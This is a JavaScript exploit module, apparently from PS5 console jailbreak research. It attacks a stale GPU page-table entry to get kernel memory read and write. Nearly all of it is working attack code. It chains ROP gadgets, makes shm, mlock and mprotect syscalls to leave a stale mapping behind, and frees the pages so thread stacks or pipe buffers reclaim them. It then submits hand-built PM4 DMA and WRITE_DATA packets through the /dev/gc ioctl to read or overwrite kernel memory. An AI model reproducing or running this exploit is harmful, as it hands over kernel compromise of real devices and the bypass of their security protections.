/*
 * GPU stale-PTE kernel read - reconstructed draft (2026-12-16).
 *
 * Rebuilt from the write-up only:
 *   PS5-14.00-research/findings/ps5-14.00-kernel-read.md
 * The original probe source does not exist anywhere in the workspace, git
 * history or Downloads (checked in the previous session).
 *
 * This file defines ONE probe in the AGGR_PROBES style (see probes.js for the
 * A.* contract). It is a separate object so it can be reviewed on its own;
 * to use it, merge the property into AGGR_PROBES:
 *
 *   AGGR_PROBES.gpu_stale_read = AGGR_PROBES_GPU.gpu_stale_read;
 *
 * Everything runs inside the ONE-pivot linear ROP chain. No JS writes happen
 * outside the stage arena: every byte that must land in another mapping is
 * written by a syscall (write(2) into a shm object, read(2) back out of a pipe).
 *
 * Sequence (write-up section 2.2), with the syscall numbers recorded in
 * KERNEL_RW_STRATEGY_2026-12-15.md:
 *
 *   1. shm_open(SHM_ANON) + ftruncate(N*16 KiB) + fill the object with PAT
 *   2. mmap FILL  (MAP_SHARED)   - documented fill mapping
 *      mmap P     (MAP_PRIVATE, PROT_READ|PROT_GPU_READ) - the victim
 *   3. mlock(P)                 - entry becomes USER_WIRED
 *      mprotect(P, + CPU write) - COW clone: unwires the old pages, GPU PTEs
 *                                 are NOT refreshed because (old^new)&0x30 == 0
 *   4. ftruncate(fd, 0)         - the old pages are freed to container 0
 *      (optional) mprotect(P, + PROT_GPU_WRITE) - LATEGPUW: attribute-only
 *                                 rewrite of the stale PTEs (write path only)
 *   5. thr_new threads parked in blocking select() - reclaim the freed pages
 *      with kernel thread stacks
 *   6. ioctl(/dev/gc, 0xc0108102, {0,1,&ib}) with ib = {0xc0023f00, CMD, 7}
 *      and CMD = PM4 DMA_DATA packet  P -> DST, 0x4000 bytes
 *   7. copy DST back into the stage through a pipe, so the generic probe hook
 *      can hexdump it as PROBE_BUF entries (the hook only reads the stage).
 *
 * Read-path miss is harmless: PAT is returned when nothing reclaimed.
 *
 * spec (all optional):
 *   { "mode": "full"|"map",     // "map" stops after the mprotect (safe check
 *                              // of addresses and fd numbers, no free/submit)
 *     "kids": 8,               // thr_new spray count (stage-limited, see notes)
 *     "stack_size": 4096,      // per-child user stack
 *     "settle_ms": 50,         // sleep after the spray
 *     "gpu_wait_ms": 100,      // sleep after the ioctl before reading DST
 *     "write_path": false,     // add the LATEGPUW attr-only GPU_WRITE mprotect
 *     "fd_shm": 5, "fd_cmd": 6, "fd_gc": 5, "fd_pipe": 7 }
 */

var AGGR_PROBES_GPU = {
  gpu_stale_read: function (A) {
    var s = A.spec || {};
    var T = native_context.targets;

    // ---------- fixed VAs and sizes (DOCUMENTED, write-up 3.1 / 8) ----------
    var P    = 0x600100000;   // victim mapping, 4 pages
    var DST  = 0x600010000;   // GPU DMA readback destination
    var CMD  = 0x600000000;   // GPU command buffer (IB content fetched by the CP)
    var FILL = 0x600200000;   // shared fill mapping of the victim shm object
    var SZ   = 0x4000;        // 4 pages

    // ---------- protection and mapping flags ----------
    var PROT_R = 0x1, PROT_W = 0x2, GPU_R = 0x10, GPU_W = 0x20;
    var MAP_SHARED = 0x1, MAP_PRIVATE = 0x2, MAP_ANON = 0x1000;

    // ---------- syscall numbers (13.60 sysent names) ----------
    var S_read = 3, S_write = 4, S_open = 5, S_close = 6, S_pipe = 42, S_ioctl = 54,
        S_munmap = 73, S_mprotect = 74, S_select = 93, S_mlock = 203, S_nanosleep = 240,
        S_thr_new = 455, S_mmap = 477, S_ftruncate = 480, S_shm_open = 482;

    // ---------- fd map ----------
    // GUESS: at probe start the lowest free fd is 5 (the KASLR block closes
    // its socket). Order below: victim shm = 5, CMD shm = 6 (opened before the
    // victim fd is closed), /dev/gc = 5 after close(5), pipe = 7/8.
    // Every return is dumped as PROBE_CALL; fix the spec after the first run.
    // In 'dmem_cmd' mode the CMD buffer is a /dev/dmem0 mapping instead (the
    // shm block is skipped): dmem fd 5, pipe 8/9, /dev/gc 10.
    var mode = s.mode || 'full';
    var isDmem = (mode === 'dmem_cmd');
    var warmup = !!s.warmup;
    var kwrite = !!s.kwrite;
    var SHM_FD = (s.fd_shm  !== undefined) ? s.fd_shm  : 5;
    var CMD_FD = (s.fd_cmd  !== undefined) ? s.fd_cmd  : ((warmup || kwrite) ? 9 : 8);
    var DMEM_FD = (s.fd_dmem !== undefined) ? s.fd_dmem : 8;  // measured: /dev/dmem0 -> 8
    var GC_FD  = (s.fd_gc   !== undefined) ? s.fd_gc   : (isDmem ? 28 : ((warmup || kwrite) ? 8 : 5));
    var PIPE_R = (s.fd_pipe !== undefined) ? s.fd_pipe : (isDmem ? 5 : ((warmup || kwrite) ? 10 : 9));
    var PIPE_W = (s.fd_pipe_w !== undefined) ? s.fd_pipe_w : PIPE_R + 1;

    var lo = function (v) { return v % 4294967296; };
    var hi = function (v) { return Math.floor(v / 4294967296); };

    // ---------- stage buffers ----------
    // PAT sentinel: one page, written 4x into the shm object.
    // In 'dma' self-test mode the source page is a live shm mapping filled
    // with 0x5a: if the packet executes, DST reads back 0x5a. No stale PTE,
    // no free, no spray.
    var isDma = (mode === 'dma' || mode === 'pm4_write' || isDmem);
    var PAT = isDma ? 0x5a5a5a5a5a5a5a5an : 0x4141414141414141n;
    var PATBUF = A.malloc(0x1000);
    for (var pz = 0; pz < 0x1000; pz += 8) A.write64(PATBUF + pz, PAT);

    // PM4 packet: either the DMA_DATA read (7 dwords) or, with ib_nop, a
    // block of the driver's own NOP (0x80000000) to prove IB execution with
    // no DMA address that could fault.
    var PM4 = A.malloc(0x40); A.zero(PM4, 0x40);
    var IB_DWORDS = 7;
    if (s.ib_nop) {
      IB_DWORDS = 8;
      for (var nz = 0; nz < IB_DWORDS; nz++) A.write32(PM4 + nz * 4, 0x80000000);
    } else if (mode === 'pm4_write') {
      // WRITE_DATA (op 0x37), memory destination - the form the corpus
      // executed on hardware: {hdr, ctrl=0x200 (dst_sel=2), addr_lo, addr_hi,
      // value}, 5 dwords.
      IB_DWORDS = 5;
      A.write32(PM4 + 0x00, 0xC0033700);          // pm4_type3_header(0x37, 4)
      A.write32(PM4 + 0x04, 0x00000200);          // dst_sel=2 (memory)
      A.write32(PM4 + 0x08, lo(DST));
      A.write32(PM4 + 0x0c, hi(DST));
      A.write32(PM4 + 0x10, 0xdeadbeef);          // marker written by the GPU
    } else {
      // Header from the working builder in
      // ps5-freebsd-loader-main/source/gpu.c: it encodes count-1, not count:
      //   ((3) << 30) | ((count-1) << 16) | (opcode << 8)
      // DMA_DATA opcode 0x50, count 6 -> 0xC0055000 (not 0xC0065000).
      A.write32(PM4 + 0x00, 0xC0055000);          // pm4_type3_header(0x50, 6)
    A.write32(PM4 + 0x04, 0x8C00C000);          // dma_data_header()
    A.write32(PM4 + 0x08, lo(P));               // src lo
    A.write32(PM4 + 0x0c, hi(P));               // src hi
    A.write32(PM4 + 0x10, lo(DST));             // dst lo
    A.write32(PM4 + 0x14, hi(DST));             // dst hi
      A.write32(PM4 + 0x18, SZ & 0x1FFFFF);       // byte count (loader masks 0x1FFFFF)
      // NOTE: the write-up says "header = pm4_type3_header(...) combined with
      // dma_data_header() = 0x8c00c000". Here the header and the control dword
      // are the first two dwords (the only layout that gives 7 dwords total,
      // matching the IB size "7"). If the CP rejects it, try
      // PM4[0] = 0xC0065000 | 0x8C00C000 and shift the rest.
    }

    // Second packet, aimed at the stale PTE itself: WRITE_DATA (memory form)
    // writing 0xdeadbeef at P. Used only by the kwrite test. With
    // spec.kwrite_target = 'dst' it aims at DST instead - a control that
    // checks whether the second IB executes at all.
    var KWT = (s.kwrite_target === 'dst') ? DST : P;
    var PM4W = A.malloc(0x40); A.zero(PM4W, 0x40);
    A.write32(PM4W + 0x00, 0xC0033700);
    A.write32(PM4W + 0x04, 0x00000200);
    A.write32(PM4W + 0x08, lo(KWT));
    A.write32(PM4W + 0x0c, hi(KWT));
    A.write32(PM4W + 0x10, 0xdeadbeef);

    // IB array entry (16 bytes): {0xc0023f00, addr_lo, addr_hi, size|valid}.
    var IBA = A.malloc(0x10); A.zero(IBA, 0x10);
    A.write32(IBA + 0x0, 0xc0023f00);
    A.write32(IBA + 0x4, lo(CMD));
    A.write32(IBA + 0x8, hi(CMD));
    A.write32(IBA + 0xc, 0x80000000 | IB_DWORDS); // kernel ORs vmid into dword3

    // ioctl arg (16 bytes): {flags=0, num_ibs=1, ib_array_va}.
    var IARG = A.malloc(0x10); A.zero(IARG, 0x10);
    A.write32(IARG + 0x0, 0);
    A.write32(IARG + 0x4, 1);
    A.write64(IARG + 0x8, IBA);

    // Second submit: the WRITE_DATA packet at CMD+0x20.
    var IBA2 = A.malloc(0x10); A.zero(IBA2, 0x10);
    A.write32(IBA2 + 0x0, 0xc0023f00);
    A.write32(IBA2 + 0x4, lo(CMD + 0x20));
    A.write32(IBA2 + 0x8, hi(CMD + 0x20));
    A.write32(IBA2 + 0xc, 0x80000000 | 5);
    var IARG2 = A.malloc(0x10); A.zero(IARG2, 0x10);
    A.write32(IARG2 + 0x0, 0);
    A.write32(IARG2 + 0x4, 1);
    A.write64(IARG2 + 0x8, IBA2);

    var gcpath = A.malloc(16);
    A.write_string(gcpath, '/dev/gc');
    var dmempath = A.malloc(16);
    A.write_string(dmempath, '/dev/dmem0');

    // Poison pattern for DST: if the DMA never runs, DST still shows this.
    var EE = 0xeeeeeeeeeeeeeeeEn;
    var EEBUF = A.malloc(0x1000);
    for (var ez = 0; ez < 0x1000; ez += 8) A.write64(EEBUF + ez, EE);

    // Refresh discriminator: written into P's COW copies after the free. If a
    // later DMA still returns PAT, the GPU PTE is stale; if it returns 0xbb,
    // the GPU PTE was refreshed to the copies.
    var BB = 0xbbbbbbbbbbbbbbbbn;
    var BBBUF = A.malloc(0x1000);
    for (var bz = 0; bz < 0x1000; bz += 8) A.write64(BBBUF + bz, BB);

    // Reclaim-by-pipe-spray: each extra pipe allocates a 16 KiB kernel
    // buffer (fresh pages from the free list) whose content we control.
    var pipeSpray = (s.pipe_spray !== undefined) ? s.pipe_spray : (kwrite ? 16 : 0);
    var MARKBUF = A.malloc(0x1000);
    for (var mz = 0; mz < 0x1000; mz += 8) A.write64(MARKBUF + mz, 0x4d4d4d4d4d4d4d4dn);
    var PIPEARR = A.malloc(Math.max(8, pipeSpray * 8)); A.zero(PIPEARR, Math.max(8, pipeSpray * 8));

    var DUMP = A.malloc(SZ); A.zero(DUMP, SZ);
    var PIPEFDS = A.malloc(8); A.zero(PIPEFDS, 8);

    var settle_ts = A.malloc(16); A.zero(settle_ts, 16);
    A.write64(settle_ts + 8, (s.settle_ms !== undefined ? s.settle_ms : 50) * 1000000);
    var wait_ts = A.malloc(16); A.zero(wait_ts, 16);
    A.write64(wait_ts + 8, (s.gpu_wait_ms !== undefined ? s.gpu_wait_ms : 100) * 1000000);

    // ---------- thr_new spray, parked in blocking select() ----------
    // (write-up 3.1: children park in select(0,NULL,NULL,NULL,NULL) so their
    // kernel stacks are stable). By default every child shares ONE user
    // stack: a parked child never returns from select, and syscall entry
    // switches to the kernel stack, so the user stack only holds the
    // identical return frame. That frees the stage budget for many more
    // threads (the write-up used 64-128; each thread's kernel stack is what
    // reclaims our freed pages).
    var kids = (mode === 'map' || isDma) ? 0 : ((s.kids !== undefined) ? s.kids : 24);
    var STACK = s.stack_size || 0x1000;
    var sharedStack = (s.shared_stack !== false);
    var params = [];
    var markers = [];
    var makeChain = function (stack, marker) {
      var L = stack + STACK - 0x200;
      for (var sj = 0; sj < STACK; sj += 8) A.write64(stack + sj, L);
      var q = 0;
      var em = function (v) { A.write64(L + q, v); q += 8; };
      // Prove the child ran: marker = getpid().
      em(T.pop_rax); em(20);
      em(T.syscall_wrapper);
      em(T.pop_rdi); em(marker);
      em(T.store_rax);
      // Park: select(0, NULL, NULL, NULL, NULL) blocks forever.
      var park = q;
      em(T.pop_rax); em(S_select);
      em(T.pop_rdi); em(0);
      em(T.pop_rsi); em(0);
      em(T.pop_rdx); em(0);
      em(T.pop_rcx); em(0);
      em(T.pop_r8);  em(0);
      em(T.syscall_wrapper);
      em(T.pop_rsp); em(L + park);   // loop back if select ever returns
    };
    var sharedStackAddr = 0;
    if (kids > 0 && sharedStack) {
      sharedStackAddr = A.malloc(STACK);
      A.zero(sharedStackAddr, STACK);
      var sharedMarker = A.malloc(8);
      A.write64(sharedMarker, 0xdeadbeef);
      markers.push(sharedMarker);
      makeChain(sharedStackAddr, sharedMarker);
    }
    for (var kk = 0; kk < kids; kk++) {
      var stack = sharedStack ? sharedStackAddr : A.malloc(STACK);
      if (!sharedStack) {
        A.zero(stack, STACK);
        var marker = A.malloc(8);
        A.write64(marker, 0xdeadbeef);
        markers.push(marker);
        makeChain(stack, marker);
      }
      var param = A.malloc(0x68); A.zero(param, 0x68);
      A.write64(param, T.pop_rsp);   // start_func
      A.write64(param + 16, stack);  // stack_base
      A.write64(param + 24, STACK);  // stack_size
      var ctid = A.malloc(8); A.zero(ctid, 8);
      A.write64(param + 48, ctid);   // child_tid
      params.push(param);
    }

    // ---------- the linear plan ----------
    A.meta.probe_start = A.callsLen() + 1;

    // Bisect support: with spec.stop = N, push only the first N calls of the
    // plan. If stop=N hangs but stop=N-1 returns, call N is the blocker.
    var stopAt = s.stop || 0;
    var pushC = function (c) {
      if (!stopAt || A.callsLen() - A.meta.probe_start + 1 < stopAt) A.push(c);
    };

    // Composable plan blocks.
    var blkFillVictim = function () {
      pushC(A.syscall(S_shm_open, [1, 2, 0]));                  // SHM_ANON=(char*)1, O_RDWR
      pushC(A.syscall(S_ftruncate, [SHM_FD, SZ]));
      for (var pw = 0; pw < SZ / 0x1000; pw++) pushC(A.syscall(S_write, [SHM_FD, PATBUF, 0x1000]));
      pushC(A.syscall(S_mmap, [FILL, SZ, PROT_R | PROT_W, MAP_SHARED, SHM_FD, 0]));
      pushC(A.syscall(S_mmap, [P, SZ, PROT_R | GPU_R, MAP_PRIVATE, SHM_FD, 0]));
    };
    var blkWire = function () {
      pushC(A.syscall(S_mlock, [P, SZ]));                       // USER_WIRED
      pushC(A.syscall(S_mprotect, [P, SZ, PROT_R | PROT_W | GPU_R])); // COW clone, no GPU refresh
    };
    var blkFree = function () {
      // The shared FILL mapping still references the pages: with it alive,
      // ftruncate cannot free them and the spray has nothing to reclaim.
      pushC(A.syscall(S_munmap, [FILL, SZ]));
      pushC(A.syscall(S_ftruncate, [SHM_FD, 0]));               // free the old pages
      if (s.write_path) {
        // LATEGPUW: attribute-only rewrite of the stale PTEs (write path).
        pushC(A.syscall(S_mprotect, [P, SZ, PROT_R | PROT_W | GPU_R | GPU_W]));
      }
    };
    var blkCmd = function () {
      if (isDmem) {
        pushC(A.syscall(S_open, [dmempath, 2, 0]));             // /dev/dmem0 -> DMEM_FD
        pushC(A.syscall(S_mmap, [CMD, 0x1000, PROT_R | PROT_W | GPU_R, MAP_SHARED, DMEM_FD, 0]));
      } else {
        pushC(A.syscall(S_shm_open, [1, 2, 0]));
        pushC(A.syscall(S_ftruncate, [CMD_FD, 0x1000]));
        pushC(A.syscall(S_write, [CMD_FD, PM4, IB_DWORDS * 4]));
        pushC(A.syscall(S_mmap, [CMD, 0x1000, PROT_R | PROT_W | GPU_R, MAP_SHARED, CMD_FD, 0]));
      }
    };
    var blkCmd2 = function () {
      // CMD holds two packets: the DMA read at CMD, the WRITE_DATA at CMD+0x20.
      pushC(A.syscall(S_shm_open, [1, 2, 0]));
      pushC(A.syscall(S_ftruncate, [CMD_FD, 0x2000]));
      pushC(A.syscall(S_write, [CMD_FD, PM4, IB_DWORDS * 4]));
      pushC(A.syscall(S_write, [CMD_FD, PM4W, 5 * 4]));
      pushC(A.syscall(S_mmap, [CMD, 0x2000, PROT_R | PROT_W | GPU_R, MAP_SHARED, CMD_FD, 0]));
    };
    var blkDst = function () {
      pushC(A.syscall(S_mmap, [DST, SZ, PROT_R | PROT_W | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE, -1, 0]));
    };
    var blkPipe = function () { pushC(A.syscall(S_pipe, [PIPEFDS])); };
    var blkPipeSpray = function () {
      // Control pipe took PIPE_R/PIPE_W; pipe k then gets PIPE_R+2+2k and
      // PIPE_R+3+2k (read, write). Dump PIPEARR to verify.
      for (var pk = 0; pk < pipeSpray; pk++) {
        pushC(A.syscall(S_pipe, [PIPEARR + pk * 8]));
        pushC(A.syscall(S_write, [PIPE_R + 3 + pk * 2, MARKBUF, 0x1000]));
      }
    };
    var blkPoison = function () {
      for (var poff = 0; poff < SZ; poff += 0x1000) {
        pushC(A.syscall(S_write, [PIPE_W, EEBUF, 0x1000]));
        pushC(A.syscall(S_read, [PIPE_R, DST + poff, 0x1000]));
      }
    };
    var blkOpenGc = function () { pushC(A.syscall(S_open, [gcpath, 2, 0])); };
    var blkSubmit = function () {
      pushC(A.syscall(S_ioctl, [GC_FD, 0xc0108102, IARG]));     // submit the IB
      pushC(A.syscall(S_nanosleep, [wait_ts, 0]));              // let the GPU run
    };
    var blkReadback = function () {
      for (var off = 0; off < SZ; off += 0x1000) {
        pushC(A.syscall(S_write, [PIPE_W, DST + off, 0x1000]));
        pushC(A.syscall(S_read, [PIPE_R, DUMP + off, 0x1000]));
      }
    };
    var blkSpray = function () {
      for (var sp = 0; sp < params.length; sp++) pushC(A.syscall(S_thr_new, [params[sp], 0x68]));
      pushC(A.syscall(S_nanosleep, [settle_ts, 0]));            // let children park
    };

    if (kwrite) {
      // Kernel-write test: warm up, create the stale PTE, free it, reclaim with
      // marker pipes, make the stale PTE GPU-writable (LATEGPUW) and WRITE a
      // marker through it; then read the pipes back - a changed first dword is
      // a GPU-driven kernel write.
      blkFillVictim();
      blkOpenGc();
      blkCmd2();
      blkDst();
      blkSubmit();                                             // warm-up DMA P->DST
      blkWire();
      blkFree();
      blkPipe();
      blkPipeSpray();
      pushC(A.syscall(S_mprotect, [P, SZ, PROT_R | PROT_W | GPU_R | GPU_W])); // LATEGPUW
      pushC(A.syscall(S_ioctl, [GC_FD, 0xc0108102, IARG2]));    // WRITE_DATA -> P
      pushC(A.syscall(S_nanosleep, [wait_ts, 0]));
      if (s.kwrite_check !== false) {
        // Read the target back (CPU mapping): P shows the COW copies, DST is
        // plain memory. If the WRITE_DATA went there, we see 0xdeadbeef.
        pushC(A.syscall(S_write, [PIPE_W, KWT, 0x10]));
        pushC(A.syscall(S_read, [PIPE_R, DUMP + 0x2000, 0x10]));
      }
      for (var rk = 0; rk < pipeSpray; rk++) {
        pushC(A.syscall(S_read, [PIPE_R + 2 + 2 * rk, DUMP + rk * 0x100, 0x100]));
      }
    } else if (warmup) {
      // WARM-UP order (the write-up says the GPU *fault* establishes the PTEs):
      // open gc + CMD + DST first, submit once while P is fully alive so the
      // GPU touches it, then wire/COW/free and submit the real read.
      blkFillVictim();
      blkOpenGc();
      blkCmd();
      blkDst();
      blkSubmit();                                             // warm-up DMA P->DST
      blkWire();
      blkFree();
      blkPipe();
      blkPipeSpray();
      if (s.refresh_check !== false) {
        // Overwrite P's COW copies with 0xbb through the pipe (CPU mapping).
        for (var boff = 0; boff < SZ; boff += 0x1000) {
          pushC(A.syscall(S_write, [PIPE_W, BBBUF, 0x1000]));
          pushC(A.syscall(S_read, [PIPE_R, P + boff, 0x1000]));
        }
      }
      blkSpray();
      blkPoison();
      blkSubmit();                                             // real DMA
      blkReadback();
    } else {
      blkFillVictim();
      if (!isDma) blkWire();
      if (!isDma && mode !== 'map') blkFree();
      blkCmd();
      blkDst();
      pushC(A.syscall(S_close, [SHM_FD]));                      // frees fd 5 for /dev/gc

      if (mode !== 'map') {
        blkSpray();
        blkPipe();
        blkPoison();
        if (isDmem) {
          // Copy the PM4 packet into the DMEM-backed CMD mapping via the pipe.
          pushC(A.syscall(S_write, [PIPE_W, PM4, IB_DWORDS * 4]));
          pushC(A.syscall(S_read, [PIPE_R, CMD, IB_DWORDS * 4]));
        }
        blkOpenGc();
        blkSubmit();
        blkReadback();
      }
    }

    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;

    // The generic hook caps each PROBE_BUF at 0x40 bytes. For the kwrite test
    // the decisive bytes are the first 0x40 of each pipe readback plus p_after,
    // and they go first so beacon loss cannot swallow them.
    var pb = {};
    if (kwrite) {
      pb['p_after'] = { ptr: DUMP + 0x2000, size: 0x10 };
      for (var pk2 = 0; pk2 < pipeSpray; pk2++) {
        var pt2 = pk2.toString(16);
        while (pt2.length < 2) pt2 = '0' + pt2;
        pb['pk' + pt2] = { ptr: DUMP + pk2 * 0x100, size: 0x40 };
      }
    } else {
      for (var bi = 0; bi < SZ / 0x40; bi++) {
        var tag = bi.toString(16);
        while (tag.length < 2) tag = '0' + tag;
        pb['dst' + tag] = { ptr: DUMP + bi * 0x40, size: 0x40 };
      }
    }
    for (var mk = 0; mk < markers.length; mk++) pb['m' + mk] = { ptr: markers[mk], size: 8 };
    pb['pipefds'] = { ptr: PIPEFDS, size: 8 };
    pb['pipearr'] = { ptr: PIPEARR, size: Math.min(Math.max(8, pipeSpray * 8), 0x40) };
    A.meta.probe_bufs = pb;
  }
};
